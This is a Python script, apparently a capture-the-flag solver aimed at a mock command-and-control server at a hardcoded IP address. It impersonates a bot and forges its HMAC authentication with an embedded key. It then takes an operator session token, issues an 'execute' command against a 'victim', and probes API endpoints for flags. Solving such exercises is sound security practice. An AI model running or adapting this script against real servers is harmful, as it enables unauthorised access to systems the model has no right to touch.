#!/usr/bin/env python3
"""C2: execute без -L, результаты с Authorization: Bearer."""
import hashlib, hmac, json, re, subprocess, time
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
KEY = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')

def req(method, path, obj=None, form=None, token=None, follow=False):
    cmd = ['curl', '-sS', '-m', '20', '-A', UA, '-X', method, C + path, '-H', 'Accept: application/json,*/*']
    if follow: cmd.append('-L')
    if token: cmd += ['-H', 'Authorization: Bearer ' + token]
    if obj is not None:
        cmd += ['-H', 'Content-Type: application/json', '-d', json.dumps(obj)]
    if form is not None:
        cmd += ['-H', 'Content-Type: application/x-www-form-urlencoded', '--data', form]
    return subprocess.run(cmd, capture_output=True, text=True).stdout

reg = json.loads(req('POST', '/api/register', {'bot_id': 'tb01'}))
ch = reg['challenge']
resp = hmac.new(KEY, bytes.fromhex(ch), hashlib.sha256).hexdigest()
auth = json.loads(req('POST', '/api/auth', {'bot_id': 'tb01', 'challenge': ch, 'response': resp}))
panel, tok = auth['operator_panel'], auth['session_token']
print('token:', tok[:24], '...')

out = req('POST', panel + '/victim/tb01/execute', form='cmd_id=0x42')
print('\n════ execute 0x42 (без -L) ════')
print(out[:600])
for m in FLAG.finditer(out): print('!!! ФЛАГ:', m.group(0))
time.sleep(0.5)

for path, obj in [(panel + '/victim/tb01', None),
                  ('/api/command', {'bot_id': 'tb01'}),
                  ('/api/data', {'bot_id': 'tb01'}),
                  ('/api/result', {'bot_id': 'tb01', 'cmd': '0x42', 'data': {'status': 'success', 'message': 'ACK'}}),
                  ('/api/result', {'bot_id': 'tb01'})]:
    o = req('POST' if obj else 'GET', path, obj=obj, token=tok, follow=True)
    hits = FLAG.findall(o)
    print(f'\n════ {path} ════ длина {len(o)} флаги={hits}')
    if hits:
        for h in hits: print('!!! ФЛАГ:', h)
    else:
        print(o[:500])
    time.sleep(0.4)
